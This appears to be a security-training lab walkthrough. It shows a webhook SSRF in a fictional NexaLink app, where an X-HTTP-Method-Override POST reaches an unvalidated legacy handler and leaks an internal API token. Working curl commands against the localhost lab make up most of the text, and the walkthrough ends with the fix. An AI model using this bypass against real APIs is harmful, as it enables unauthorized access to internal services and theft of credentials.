# REST-06 · The other way to PATCH

## Goal

Read the Ops Console's queue stats API token (`admin.nexalink.internal`, page `/queues`) through a webhook managed
with the REST API. `PATCH /api/v2/webhooks/{id}` checks a new endpoint before it saves it.

## Steps

1. Open http://127.0.0.1:9080, sign in as `maya.chen` (password `NexaLink!2026`) and create an API key in
   **Settings → API keys**. The key is shown once.
2. Read the API documentation (**Developers → REST API**, or `GET /api/v2/openapi.json`). Webhook subscriptions are
   `GET` and `PATCH /api/v2/webhooks/{id}`, with deliveries and pings under it. Webhook 5 is **Link audit trail**.
3. Try the Ops Console as the endpoint:

   ```
   curl -s -X PATCH http://127.0.0.1:9080/api/v2/webhooks/5 -H "Authorization: Bearer $KEY" \
     -H 'Content-Type: application/json' -d '{"url": "http://admin.nexalink.internal/queues"}'
   ```

   `422` "That endpoint is on an internal address." The update path checks.
4. Send the same update as `POST`:

   ```
   curl -si -X POST http://127.0.0.1:9080/api/v2/webhooks/5 -H "Authorization: Bearer $KEY" \
     -H 'Content-Type: application/json' -d '{"url": "http://admin.nexalink.internal/queues"}'
   ```

   `405` with `Allow: GET, PATCH` and a helpful message: clients behind proxies that drop `PATCH` can send `POST`
   with `X-HTTP-Method-Override`. Do that:

   ```
   curl -s -X POST http://127.0.0.1:9080/api/v2/webhooks/5 -H "Authorization: Bearer $KEY" \
     -H 'X-HTTP-Method-Override: PATCH' \
     -H 'Content-Type: application/json' -d '{"url": "http://admin.nexalink.internal/queues"}'
   ```

   `200`: the webhook now has the Ops Console as its endpoint.
5. Make a delivery and read it:

   ```
   curl -s -X POST http://127.0.0.1:9080/api/v2/webhooks/5/pings -H "Authorization: Bearer $KEY"
   ```

   The delivery's `response` holds the first 1 KB of the answer, including
   `Stats API token: <code>…20 characters…</code>`. The academy marks the lab solved.

## Why it works

The override reaches an older update handler, kept for SDK 1.x, from before endpoints were checked on save. Two
routes write the same field, and only one of them validates it. The deliveries trust the stored URL because "it
was checked when it was saved", so the unchecked value becomes a second-order request.

## In the patched build

Every update path goes through the same check, and every delivery goes through `safe_fetch` again (R9). The
override update answers `422`, and a URL stored before still gets "We couldn't fetch that URL." at delivery. The
academy records the attempts as *blocked*.
